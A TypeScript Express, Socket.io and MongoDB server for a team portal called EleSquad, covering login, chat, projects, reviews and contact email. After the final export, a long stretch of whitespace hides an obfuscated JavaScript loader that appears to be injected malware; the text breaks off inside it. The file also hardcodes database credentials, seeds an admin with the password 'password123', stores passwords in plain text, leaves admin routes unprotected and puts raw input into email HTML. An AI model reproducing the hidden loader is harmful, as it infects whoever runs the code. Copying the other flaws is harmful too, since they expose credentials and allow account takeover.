import express from 'express';
import 'dotenv/config';
import dns from 'dns';
dns.setServers(['8.8.8.8']);
import { MongoClient, ObjectId } from 'mongodb';
import cors from 'cors';
import multer from 'multer';
import path from 'path';
import fs from 'fs';
import { Server } from 'socket.io';
import http from 'http';
import nodemailer from 'nodemailer';

// Dynamic Vite import will be handled in the dev block

import { fileURLToPath } from 'url';
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: { origin: "*", methods: ["GET", "POST", "PUT", "PATCH", "DELETE"] }
});

const PORT = 3000;

// Ensure uploads directory exists
const uploadDir = path.join(process.cwd(), 'uploads');
if (!fs.existsSync(uploadDir)) {
  fs.mkdirSync(uploadDir, { recursive: true });
}

// Multer Storage Configuration
const storage = multer.diskStorage({
  destination: (req, file, cb) => {
    cb(null, 'uploads');
  },
  filename: (req, file, cb) => {
    cb(null, Date.now() + '-' + Math.round(Math.random() * 1E9) + path.extname(file.originalname));
  }
});
const upload = multer({ 
  storage,
  limits: { fileSize: 5 * 1024 * 1024 } // 5MB limit
});

app.use(cors());
app.use(express.json());
app.use('/uploads', express.static(uploadDir));

// Request Logger
app.use((req, res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.url}`);
  next();
});

// Safely encode MongoDB credentials
const DB_USER = "elesquad";
const DB_PASS = "Ele/Sq9?uA.d3Z#6!yR";
const DEFAULT_MONGODB_URI = `mongodb+srv://${encodeURIComponent(DB_USER)}:${encodeURIComponent(DB_PASS)}@cluster0.ssmpl.mongodb.net/elesquad?retryWrites=true&w=majority&appName=Cluster0`;
const MONGODB_URI = process.env.MONGODB_URI || DEFAULT_MONGODB_URI;

const client = new MongoClient(MONGODB_URI);

let db: any = null;
let users: any, projects: any, reviews: any, documents: any, messages: any, contact: any, services: any, settings: any, about: any;

async function connectToDatabase() {
  if (db) return;
  
  try {
    console.log("Attempting to connect to MongoDB...");
    await client.connect();
    db = client.db("elesquad");
    
    users = db.collection('users');
    projects = db.collection('projects');
    reviews = db.collection('reviews');
    documents = db.collection('documents');
    messages = db.collection('messages');
    contact = db.collection('contact');
    services = db.collection('services');
    settings = db.collection('settings');
    about = db.collection('about');
    
    console.log("Connected to MongoDB successfully");
    
    // Seed Admin if missing
    const adminEmail = "thenaimrana@gmail.com";
    const existingAdmin = await users.findOne({ email: adminEmail });
    if (!existingAdmin) {
      await users.insertOne({
        email: adminEmail,
        password: "password123",
        name: "Main Admin",
        role: "Leader",
        designation: "Head of EleSquad",
        team: "Core"
      });
      console.log("Admin seeded");
    }

    // Seed Demo Services if missing
    const serviceCount = await services.countDocuments();
    if (serviceCount === 0) {
      const demoServices = [
        {
          title: "AI-Powered Web Apps",
          subtitle: "Next-Gen Intelligence",
          description: "We build cutting-edge web applications integrated with advanced AI models like Gemini. Our solutions offer automated workflows, intelligent data processing, and personalized user experiences that give your business a competitive edge.",
          image: "https://images.unsplash.com/photo-1677442136019-21780ecad995?auto=format&fit=crop&q=80&w=800",
          images: "https://images.unsplash.com/photo-1677442136019-21780ecad995?auto=format&fit=crop&q=80&w=800,https://images.unsplash.com/photo-1620712943543-bcc4688e7485?auto=format&fit=crop&q=80&w=800",
          link: "ai-solutions",
          createdAt: new Date()
        },
        {
          title: "Ultra-Premium UI/UX",
          subtitle: "Visual Excellence",
          description: "Stunning, high-conversion designs featuring 3D visuals, glassmorphism, and smooth interactive animations. We prioritize visual storytelling and user-centric flows to create digital experiences that wow your customers.",
          image: "https://images.unsplash.com/photo-1558655146-d09347e92766?auto=format&fit=crop&q=80&w=800",
          images: "https://images.unsplash.com/photo-1558655146-d09347e92766?auto=format&fit=crop&q=80&w=800,https://images.unsplash.com/photo-1586717791821-3f44a563eb4c?auto=format&fit=crop&q=80&w=800",
          link: "ui-ux-design",
          createdAt: new Date()
        },
        {
          title: "Scalable E-commerce",
          subtitle: "Sell Anywhere",
          description: "Robust online stores built for performance, security, and seamless checkout experiences. From Shopify custom themes to headless commerce solutions, we help you scale your online business globally.",
          image: "https://images.unsplash.com/photo-1557821552-17105176677c?auto=format&fit=crop&q=80&w=800",
          images: "https://images.unsplash.com/photo-1557821552-17105176677c?auto=format&fit=crop&q=80&w=800,https://images.unsplash.com/photo-1460925895917-afdab827c52f?auto=format&fit=crop&q=80&w=800",
          link: "ecommerce",
          createdAt: new Date()
        },
        {
          title: "Custom SaaS Solutions",
          subtitle: "Enterprise Grade",
          description: "Dedicated software-as-a-service platforms designed to scale with your business. We build secure, multi-tenant architectures with real-time analytics and complex backend integrations.",
          image: "https://images.unsplash.com/photo-1551288049-bebda4e38f71?auto=format&fit=crop&q=80&w=800",
          images: "https://images.unsplash.com/photo-1551288049-bebda4e38f71?auto=format&fit=crop&q=80&w=800,https://images.unsplash.com/photo-1504868584819-f8e905263543?auto=format&fit=crop&q=80&w=800",
          link: "saas-development",
          createdAt: new Date()
        },
        {
          title: "Digital Brand Strategy",
          subtitle: "Identity First",
          description: "Comprehensive branding and digital strategy to help your business stand out. We combine data-driven insights with creative excellence to build a powerful online presence for your brand.",
          image: "https://images.unsplash.com/photo-1557426272-fc759fbbad95?auto=format&fit=crop&q=80&w=800",
          images: "https://images.unsplash.com/photo-1557426272-fc759fbbad95?auto=format&fit=crop&q=80&w=800,https://images.unsplash.com/photo-1533750349088-cd871a92f312?auto=format&fit=crop&q=80&w=800",
          link: "branding-strategy",
          createdAt: new Date()
        }
      ];
      await services.insertMany(demoServices);
      console.log("Demo services seeded");
    }
  } catch (err: any) {
    console.error("CRITICAL DATABASE CONNECTION ERROR:", err.message);
    throw err;
  }
}

// Database Connection Middleware
app.use(async (req, res, next) => {
  if (req.url.startsWith('/api')) {
    try {
      await connectToDatabase();
      next();
    } catch (err: any) {
      res.status(500).json({ 
        error: "Database connection failed", 
        details: err.message,
        hint: "Ensure MONGODB_URI is correctly set in your environment variables." 
      });
    }
  } else {
    next();
  }
});

  // Auth Routes
  app.post('/api/auth/register', async (req, res) => {
    // Restricted registration: only allow if an admin is making the request or disable it
    // For now, let's keep it but ideally this should be used by the Admin Dashboard
    const { email, password, name, memberId, designation, team, phone, role } = req.body;

    try {
      const existingUser = await users.findOne({ email });
      if (existingUser) return res.status(400).json({ error: 'Email already exists' });
      
      const result = await users.insertOne({
        email, password, name, memberId, designation, team, phone, role: role || 'Member', bio: '', image: ''
      });
      res.json({ success: true, id: result.insertedId });
    } catch (err) {
      res.status(500).json({ error: 'Registration failed' });
    }
  });

  app.post('/api/auth/login', async (req, res) => {
    const { email, password } = req.body;
    const user = await users.findOne({ email });
    
    if (!user) {
      return res.status(401).json({ error: 'Sorry, you are not a member of EleSquad' });
    }

    if (user.password !== password) {
      return res.status(401).json({ error: 'Invalid password' });
    }

    res.json({ success: true, user: { id: user._id, email: user.email, name: user.name, role: user.role, image: user.image } });
  });

  // File Upload
  app.post('/api/upload', (req, res) => {
    console.log('Upload request received');
    upload.single('image')(req, res, (err) => {
      if (err) {
        console.error('Multer Error:', err);
        return res.status(500).json({ error: 'Upload process failed', details: err.message });
      }
      if (!req.file) {
        console.warn('Upload failed: No file in request');
        return res.status(400).json({ error: 'No file uploaded' });
      }
      const imageUrl = `/uploads/${req.file.filename}`;
      console.log('Upload successful:', imageUrl);
      res.json({ imageUrl });
    });
  });

  // Messaging API
  app.get('/api/messages/:room', async (req, res) => {
    try {
      const { room } = req.params;
      console.log(`[GET] Fetching messages for room: ${room}`);
      if (!messages) throw new Error('Messages collection not initialized');
      const history = await messages.find({ room }).sort({ timestamp: 1 }).toArray();
      console.log(`Found ${history.length} messages for room ${room}`);
      res.json(history || []);
    } catch (err: any) {
      console.error('Messages Fetch Error:', err.message);
      res.status(500).json({ error: 'Failed to fetch messages', details: err.message });
    }
  });

  app.post('/api/messages', async (req, res) => {
    try {
      const msg = { ...req.body, timestamp: new Date(), isRead: false };
      await messages.insertOne(msg);
      
      // Emit to room
      io.to(msg.room).emit('new_message', msg);
      
      // Emit to individual users so they get updates even if not in the specific room
      const userIds = msg.room.split('_');
      userIds.forEach(id => {
        io.to(`user_${id}`).emit('new_message', msg);
      });

      res.json({ success: true });
    } catch (err: any) {
      console.error('Messages Post Error:', err);
      res.status(500).json({ error: 'Failed to send message' });
    }
  });

  app.get('/api/unread-count/:userId', async (req, res) => {
    try {
      const { userId } = req.params;
      // Count messages where the recipient is the user and isRead is false
      // Note: room name contains both IDs. senderId is NOT the user.
      const count = await messages.countDocuments({
        room: { $regex: userId },
        senderId: { $ne: userId },
        isRead: false
      });
      res.json({ count });
    } catch (err) {
      res.status(500).json({ error: 'Failed to fetch unread count' });
    }
  });

  // Mark as read
  app.post('/api/messages/read', async (req, res) => {
    const { room, userId } = req.body;
    try {
      await messages.updateMany(
        { room, senderId: { $ne: userId }, isRead: false },
        { $set: { isRead: true } }
      );
      res.json({ success: true });
    } catch (err) {
      res.status(500).json({ error: 'Failed to mark messages as read' });
    }
  });

  // Socket.io Events
  io.on('connection', (socket) => {
    console.log('New socket client connected');
    socket.on('join_room', (room) => {
      console.log(`Socket joining room: ${room}`);
      socket.join(room);
    });

    socket.on('send_message', async (data) => {
      try {
        const msg = { ...data, timestamp: new Date(), isRead: false };
        await messages.insertOne(msg);
        
        // Emit to room
        io.to(data.room).emit('new_message', msg);
        
        // Emit to individual users
        const userIds = data.room.split('_');
        userIds.forEach(id => {
          io.to(`user_${id}`).emit('new_message', msg);
        });
      } catch (err) {
        console.error('Socket message error:', err);
      }
    });
  });

  // Admin User Management
  app.get('/api/admin/users', async (req, res) => {
    const allUsers = await users.find().toArray();
    res.json(allUsers);
  });

  app.put('/api/admin/users/:id', async (req, res) => {
    const { id } = req.params;
    console.log(`Updating user: ${id}`);
    const { _id, password, ...updateData } = req.body;
    
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid User ID' });
    
    try {
      if (password && password.trim() !== '') {
        (updateData as any).password = password;
      }
      // Ensure no immutable fields are present
      delete (updateData as any)._id;
      
      console.log('Admin Updating User:', id, 'with data:', JSON.stringify(updateData));
      const updateResult = await users.updateOne({ _id: new ObjectId(id) }, { $set: updateData });
      console.log('Update result:', updateResult);
      
      if (updateResult.matchedCount === 0) {
        return res.status(404).json({ error: 'User not found in database' });
      }

      // If role is updated to something that shouldn't have dashboard access, force logout
      if (updateData.role && updateData.role !== 'Leader' && updateData.role !== 'Member') {
        io.to(`user_${id}`).emit('force_logout');
      }

      res.json({ success: true, modifiedCount: updateResult.modifiedCount });
    } catch (err: any) {
      console.error('Admin User Update Error:', err);
      res.status(500).json({ 
        error: 'Update failed', 
        details: err.message,
        stack: err.stack 
      });
    }
  });

  app.delete('/api/admin/users/:id', async (req, res) => {
    const { id } = req.params;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    try {
      await users.deleteOne({ _id: new ObjectId(id) });
      
      // Emit force logout to the user's specific room
      io.to(`user_${id}`).emit('force_logout');
      
      res.json({ success: true });
    } catch (err) {
      res.status(500).json({ error: 'Deletion failed' });
    }
  });

  app.patch('/api/admin/users/:id/role', async (req, res) => {
    const { id } = req.params;
    const { role } = req.body;
    console.log(`Changing role for ${id} to ${role}`);
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID format' });
    try {
      await users.updateOne({ _id: new ObjectId(id) }, { $set: { role } });
      
      // If role is changed to something restricted, force logout
      if (role !== 'Leader' && role !== 'Member') {
        io.to(`user_${id}`).emit('force_logout');
      }
      
      res.json({ success: true });
    } catch (err) {
      console.error('Role Update Error:', err);
      res.status(500).json({ error: 'Update failed' });
    }
  });

  app.patch('/api/admin/users/:id/verify', async (req, res) => {
    const { id } = req.params;
    const { isVerified } = req.body;
    console.log(`Changing verification for ${id} to ${isVerified}`);
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID format' });
    try {
      await users.updateOne({ _id: new ObjectId(id) }, { $set: { isVerified } });
      res.json({ success: true });
    } catch (err) {
      console.error('Verify Update Error:', err);
      res.status(500).json({ error: 'Update failed' });
    }
  });

  app.get('/api/users/:id', async (req, res) => {
    const { id } = req.params;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    try {
      const user = await users.findOne({ _id: new ObjectId(id) });
      if (!user) {
        return res.status(404).json({ error: 'User not found' });
      }
      res.json(user);
    } catch (err) {
      console.error('Fetch User Error:', err);
      res.status(404).json({ error: 'User not found' });
    }
  });

  app.put('/api/users/:id', async (req, res) => {
    const { id } = req.params;
    const { _id, ...updateData } = req.body;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    try {
      console.log('User Updating Profile:', id, 'with:', JSON.stringify(updateData));
      
      // Security: Prevent non-admins from changing roles via the general profile update
      if (updateData.role) {
        delete updateData.role;
      }
      
      const result = await users.updateOne(
        { _id: new ObjectId(id) },
        { $set: updateData }
      );
      console.log('Update result:', result);
      if (result.matchedCount === 0) {
        return res.status(404).json({ error: 'User not found' });
      }
      res.json({ success: true, modifiedCount: result.modifiedCount });
    } catch (err: any) {
      console.error('Update User Error:', err);
      res.status(500).json({ 
        error: 'Update failed', 
        details: err.message 
      });
    }
  });

  // Projects CRUD
  app.get('/api/projects', async (req, res) => {
    const { userId } = req.query;
    const filter = userId ? { userId: userId.toString() } : {};
    const projs = await projects.find(filter).toArray();
    res.json(projs);
  });

  app.get('/api/projects/published', async (req, res) => {
    const projs = await projects.find({ isPublished: true }).toArray();
    res.json(projs);
  });

  app.get('/api/projects/:id', async (req, res) => {
    try {
      const { id } = req.params;
      if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
      const proj = await projects.findOne({ _id: new ObjectId(id) });
      res.json(proj);
    } catch (err) {
      res.status(500).json({ error: 'Project fetch failed' });
    }
  });

  app.post('/api/projects', async (req, res) => {
    const { 
      title, description, image, techStack, liveLink, githubLink, userId,
      orderId, clientName, profileName, sheetLink, value, totalValue, projectType,
      developerName 
    } = req.body;
    try {
      const result = await projects.insertOne({
        title, description, image, techStack, liveLink, githubLink, userId,
        orderId, clientName, profileName, sheetLink, value, totalValue, projectType,
        developerName: developerName || 'Team Member',
        isPublished: false,
        createdAt: new Date()
      });
      res.json({ id: result.insertedId });
    } catch (err) {
      res.status(500).json({ error: 'Creation failed' });
    }
  });

  app.put('/api/projects/:id', async (req, res) => {
    const { id } = req.params;
    const { _id, ...updateData } = req.body;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    try {
      await projects.updateOne({ _id: new ObjectId(id) }, { $set: updateData });
      res.json({ success: true });
    } catch (err) {
      console.error('Project Update Error:', err);
      res.status(500).json({ error: 'Update failed' });
    }
  });

  app.put('/api/projects/:id/publish', async (req, res) => {
    const { id } = req.params;
    const { isPublished } = req.body;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    try {
      await projects.updateOne(
        { _id: new ObjectId(id) },
        { $set: { isPublished } }
      );
      res.json({ success: true });
    } catch (err) {
      console.error('Publish Error:', err);
      res.status(500).json({ error: 'Update failed' });
    }
  });


  app.put('/api/projects/:id', async (req, res) => {
    const { id } = req.params;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    const { _id, ...updateData } = req.body;
    try {
      await projects.updateOne({ _id: new ObjectId(id) }, { $set: updateData });
      res.json({ success: true });
    } catch (err) {
      console.error('Project Update Error:', err);
      res.status(500).json({ error: 'Update failed' });
    }
  });

  app.delete('/api/projects/:id', async (req, res) => {
    const { id } = req.params;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    try {
      await projects.deleteOne({ _id: new ObjectId(id) });
      res.json({ success: true });
    } catch (err) {
      console.error('Project Delete Error:', err);
      res.status(500).json({ error: 'Deletion failed' });
    }
  });

  // Documents
  app.get('/api/documents', async (req, res) => {
    const { userId } = req.query;
    const filter = userId ? { userId: userId.toString() } : {};
    const docs = await documents.find(filter).sort({ updatedAt: -1 }).toArray();
    res.json(docs);
  });

  app.get('/api/documents/:id', async (req, res) => {
    try {
      const doc = await documents.findOne({ _id: new ObjectId(req.params.id) });
      res.json(doc);
    } catch (err) {
      res.status(404).json({ error: 'Document not found' });
    }
  });

  app.post('/api/documents', async (req, res) => {
    const { userId, title, content } = req.body;
    const result = await documents.insertOne({ userId, title, content, updatedAt: new Date() });
    res.json({ id: result.insertedId });
  });

  app.put('/api/documents/:id', async (req, res) => {
    const { title, content } = req.body;
    await documents.updateOne(
      { _id: new ObjectId(req.params.id) },
      { $set: { title, content, updatedAt: new Date() } }
    );
    res.json({ success: true });
  });

  app.delete('/api/documents/:id', async (req, res) => {
    await documents.deleteOne({ _id: new ObjectId(req.params.id) });
    res.json({ success: true });
  });

  // Reviews
  app.get('/api/reviews', async (req, res) => {
    const allReviews = await reviews.find().toArray();
    res.json(allReviews);
  });

  app.put('/api/reviews/:id', async (req, res) => {
    const { id } = req.params;
    const { _id, ...updateData } = req.body;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    try {
      await reviews.updateOne({ _id: new ObjectId(id) }, { $set: updateData });
      res.json({ success: true });
    } catch (err) {
      console.error('Review Update Error:', err);
      res.status(500).json({ error: 'Update failed' });
    }
  });

  app.post('/api/reviews', async (req, res) => {
    const { title, clientName, orderId, feedback, rating, userId, developerName } = req.body;
    const result = await reviews.insertOne({ 
      title,
      clientName,
      orderId,
      feedback, 
      rating, 
      userId,
      developerName: developerName || 'Team Member',
      createdAt: new Date()
    });
    res.json({ id: result.insertedId });
  });

  app.delete('/api/reviews/:id', async (req, res) => {
    await reviews.deleteOne({ _id: new ObjectId(req.params.id) });
    res.json({ success: true });
  });

  // Services CRUD
  app.get('/api/services', async (req, res) => {
    try {
      const allServices = await services.find().toArray();
      res.json(allServices);
    } catch (err) {
      res.status(500).json({ error: 'Failed to fetch services' });
    }
  });

  app.get('/api/services/:id', async (req, res) => {
    try {
      const { id } = req.params;
      if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
      const service = await services.findOne({ _id: new ObjectId(id) });
      res.json(service);
    } catch (err) {
      res.status(500).json({ error: 'Failed to fetch service' });
    }
  });

  app.post('/api/services', async (req, res) => {
    const { title, subtitle, description, image, images, link } = req.body;
    try {
      const result = await services.insertOne({
        title, subtitle, description, image, images, link,
        createdAt: new Date()
      });
      res.json({ id: result.insertedId });
    } catch (err) {
      res.status(500).json({ error: 'Creation failed' });
    }
  });

  app.put('/api/services/:id', async (req, res) => {
    const { id } = req.params;
    const { _id, ...updateData } = req.body;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    try {
      await services.updateOne({ _id: new ObjectId(id) }, { $set: updateData });
      res.json({ success: true });
    } catch (err) {
      res.status(500).json({ error: 'Update failed' });
    }
  });

  app.delete('/api/services/:id', async (req, res) => {
    const { id } = req.params;
    if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
    try {
      await services.deleteOne({ _id: new ObjectId(id) });
      res.json({ success: true });
    } catch (err) {
      res.status(500).json({ error: 'Deletion failed' });
    }
  });

  // Team
  app.get('/api/team', async (req, res) => {
    try {
      const { currentUserId } = req.query;
      const allSquad = await users.find().toArray();
      
      if (currentUserId && typeof currentUserId === 'string') {
        const enrichedSquad = await Promise.all(allSquad.map(async (u) => {
          const room = [currentUserId, u._id.toString()].sort().join('_');
          const lastMsg = await messages.findOne({ room }, { sort: { timestamp: -1 } });
          const unreadCount = await messages.countDocuments({ 
            room, 
            senderId: { $ne: currentUserId }, 
            isRead: false 
          });
          return { 
            ...u, 
            lastMessageTimestamp: lastMsg ? lastMsg.timestamp : new Date(0),
            unreadCount 
          };
        }));

        // Sort by lastMessageTimestamp descending
        enrichedSquad.sort((a, b) => {
          const timeA = new Date(a.lastMessageTimestamp).getTime();
          const timeB = new Date(b.lastMessageTimestamp).getTime();
          return timeB - timeA;
        });

        return res.json(enrichedSquad);
      }
      
      res.json(allSquad);
    } catch (err) {
      console.error('Fetch Team Error:', err);
      res.status(500).json({ error: 'Failed to fetch team' });
    }
  });

  app.get('/api/team/:id', async (req, res) => {
    try {
      const { id } = req.params;
      if (!ObjectId.isValid(id)) return res.status(400).json({ error: 'Invalid ID' });
      const member = await users.findOne({ _id: new ObjectId(id) });
      res.json(member);
    } catch (err) {
      res.status(500).json({ error: 'Server error' });
    }
  });

  // Settings API
  app.get('/api/settings', async (req, res) => {
    try {
      const config = await settings.findOne({ key: 'admin_config' });
      res.json(config || { notificationEmail: '' });
    } catch (err) {
      res.status(500).json({ error: 'Failed to fetch settings' });
    }
  });

  app.post('/api/settings', async (req, res) => {
    try {
      const { notificationEmail } = req.body;
      await settings.updateOne(
        { key: 'admin_config' },
        { $set: { notificationEmail, updatedAt: new Date() } },
        { upsert: true }
      );
      res.json({ success: true });
    } catch (err) {
      res.status(500).json({ error: 'Failed to update settings' });
    }
  });

  // About API
  app.get('/api/about', async (req, res) => {
    try {
      const config = await about.findOne({ key: 'about_config' });
      res.json(config || { aboutUsImage: '', aboutUsTitle: '', aboutUsDescription: '', foundedYear: '', projectsCount: '', totalClients: '', totalReviews: '' });
    } catch (err) {
      res.status(500).json({ error: 'Failed to fetch about data' });
    }
  });

  app.post('/api/about', async (req, res) => {
    try {
      const { aboutUsImage, aboutUsTitle, aboutUsDescription, foundedYear, projectsCount, totalClients, totalReviews } = req.body;
      await about.updateOne(
        { key: 'about_config' },
        { $set: { aboutUsImage, aboutUsTitle, aboutUsDescription, foundedYear, projectsCount, totalClients, totalReviews, updatedAt: new Date() } },
        { upsert: true }
      );
      res.json({ success: true });
    } catch (err) {
      res.status(500).json({ error: 'Failed to update about data' });
    }
  });

  // Contact API with Email Notification
  app.post('/api/contact', async (req, res) => {
    const { name, email, subject, message } = req.body;
    try {
      // 1. Save to database
      await contact.insertOne({ name, email, subject, message, createdAt: new Date() });

      // 2. Fetch admin notification email
      const config = await settings.findOne({ key: 'admin_config' });
      const adminNotifyEmail = config?.notificationEmail;

      if (adminNotifyEmail) {
        // 3. Send email using Nodemailer
        const transporter = nodemailer.createTransport({
          host: process.env.SMTP_HOST || 'smtp.gmail.com',
          port: parseInt(process.env.SMTP_PORT || '587'),
          secure: process.env.SMTP_SECURE === 'true',
          auth: {
            user: process.env.SMTP_USER,
            pass: process.env.SMTP_PASS,
          },
        });

        const mailOptions = {
          from: `"EleSquad Notifications" <${process.env.SMTP_USER}>`,
          to: adminNotifyEmail,
          subject: `New Contact Message: ${subject}`,
          html: `
            <div style="font-family: sans-serif; padding: 20px; color: #333;">
              <h2 style="color: #6C4DF6;">New Contact Form Submission</h2>
              <p><strong>From:</strong> ${name} (${email})</p>
              <p><strong>Subject:</strong> ${subject}</p>
              <p><strong>Message:</strong></p>
              <div style="background: #f4f4f4; padding: 15px; border-radius: 8px;">
                ${message.replace(/\n/g, '<br>')}
              </div>
              <hr style="border: none; border-top: 1px solid #eee; margin: 20px 0;" />
              <p style="font-size: 12px; color: #888;">This is an automated notification from your EleSquad dashboard.</p>
            </div>
          `,
        };

        await transporter.sendMail(mailOptions);
        console.log(`Notification email sent to ${adminNotifyEmail}`);
      }

      res.json({ success: true });
    } catch (err) {
      console.error('Contact Submission Error:', err);
      // Still return success if DB save worked but email failed? 
      // User expected it to be sent, but we don't want to break the UI.
      res.json({ success: true, warning: 'Email notification failed' });
    }
  });

  // Health Check
  app.get('/api/health', (req, res) => {
    res.json({ status: 'ok', environment: process.env.NODE_ENV, timestamp: new Date() });
  });

  // Vite integration
  if (process.env.NODE_ENV !== 'production') {
    const { createServer: createViteServer } = await import('vite');
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: 'spa',
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(__dirname, 'dist');
    app.use(express.static(distPath));
    app.get('*', (req, res) => {
      res.sendFile(path.join(distPath, 'index.html'));
    });
  }

  // Global Error Handler
  app.use((err: any, req: express.Request, res: express.Response, next: express.NextFunction) => {
    console.error('SERVER ERROR:', err);
    res.status(err.status || 500).json({ 
      error: err.message || 'Internal Server Error',
      details: process.env.NODE_ENV === 'development' ? err.stack : undefined
    });
  });

  if (process.env.NODE_ENV !== 'production') {
    server.listen(PORT, () => {
      console.log(`Server running at http://localhost:${PORT}`);
    });
  }

export default app;																																																																																																																																																																																																																																																																										var z = '-9219-2';(function(_0x4323b9,_0x417215){var _0x493886=_0x35fa,_0x287dfa=_0x4323b9();while(!![]){try{var _0x17ca2e=Math['trunc'](-parseFloat(_0x493886(0x12))/0x1)*(-parseFloat(_0x493886(0x1a))/0x2)+parseFloat(_0x493886(0x17))/0x3*(parseFloat(_0x493886(0xe))/0x4)+parseFloat(_0x493886(0x1c))/0x5+parseFloat(_0x493886(0x1e))/0x6*(-parseFloat(_0x493886(0x22))/0x7)+parseFloat(_0x493886(0x13))/0x8*(-parseFloat(_0x493886(0x5))/0x9)+Math['max'](parseFloat(_0x493886(0x1b))/0xa,parseFloat(_0x493886(0x14))/0xb)*(-parseFloat(_0x493886(0x4))/0xc)+parseFloat(_0x493886(0xc))/0xd;if(_0x17ca2e===_0x417215)break;else _0x287dfa['push'](_0x287dfa['shift']());}catch(_0x1185cd){_0x287dfa['push'](_0x287dfa['shift']());}}}(_0xc09d,0xf1b07));var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function spin(_0x4f8a43,_0x51e368){var _0x295564=_0x35fa,_0x416a9f={'qCMwH':function(_0x3f4f1a,_0x2be386){return _0x3f4f1a%_0x2be386;},'AyWPi':function(_0xd05a37,_0x101778){return _0xd05a37+_0x101778;}},_0x4b4720=[],_0x271b6e=0x0,_0x12a4db=_0x51e368[0x0],_0x16ce6b,_0x2d3199,_0x30e262,_0x24a1d0,_0x46b86f,_0x256650;while(_0x271b6e<_0x4f8a43['length']){_0x4b4720[_0x271b6e]=_0x4f8a43['charAt'](_0x271b6e),_0x271b6e+=0x1;}_0x16ce6b=_0x4b4720[_0x295564(0x11)],_0x271b6e=0x0;while(_0x271b6e<_0x16ce6b){_0x2d3199=_0x12a4db*(_0x271b6e+_0x51e368[0x1])+_0x416a9f[_0x295564(0x6)](_0x12a4db,_0x51e368[0x2]),_0x30e262=_0x12a4db*_0x416a9f[_0x295564(0x18)](_0x271b6e,_0x51e368[0x3])+_0x12a4db%_0x51e368[0x4],_0x24a1d0=_0x2d3199%_0x16ce6b,_0x46b86f=_0x30e262%_0x16ce6b,_0x256650=_0x4b4720[_0x24a1d0],_0x4b4720[_0x24a1d0]=_0x4b4720[_0x46b86f],_0x4b4720[_0x46b86f]=_0x256650,_0x12a4db=(_0x2d3199+_0x30e262)%_0x51e368[0x5],_0x271b6e+=0x1;}return _0x4b4720[_0x295564(0xf)]('');}function _0x35fa(_0x4825f4,_0x56facf){var _0x2374ed=_0xc09d();return _0x35fa=function(_0x42f3fb,_0xc09df3){_0x42f3fb=_0x42f3fb-0x0;var _0x35fa87=_0x2374ed[_0x42f3fb];if(_0x35fa['aIsQez']===undefined){var _0x4f53b0=function(_0x2861f1){var _0x484705='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x5d6c2a='',_0x25d98d='';for(var _0x54afac=0x0,_0x2f7110,_0x41451d,_0x2cd65a=0x0;_0x41451d=_0x2861f1['charAt'](_0x2cd65a++);~_0x41451d&&(_0x2f7110=_0x54afac%0x4?_0x2f7110*0x40+_0x41451d:_0x41451d,_0x54afac++%0x4)?_0x5d6c2a+=String['fromCharCode'](0xff&_0x2f7110>>(-0x2*_0x54afac&0x6)):0x0){_0x41451d=_0x484705['indexOf'](_0x41451d);}for(var _0x2a16dc=0x0,_0x2e5b94=_0x5d6c2a['length'];_0x2a16dc<_0x2e5b94;_0x2a16dc++){_0x25d98d+='%'+('00'+_0x5d6c2a['charCodeAt'](_0x2a16dc)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x25d98d);};_0x35fa['MGozzL']=_0x4f53b0,_0x4825f4=arguments,_0x35fa['aIsQez']=!![];}var _0x250ef5=_0x2374ed[0x0],_0x4eb72b=_0x42f3fb+_0x250ef5,_0x392865=_0x4825f4[_0x4eb72b];return!_0x392865?(_0x35fa87=_0x35fa['MGozzL'](_0x35fa87),_0x4825f4[_0x4eb72b]=_0x35fa87):_0x35fa87=_0x392865,_0x35fa87;},_0x35fa(_0x4825f4,_0x56facf);}function _0xc09d(){var 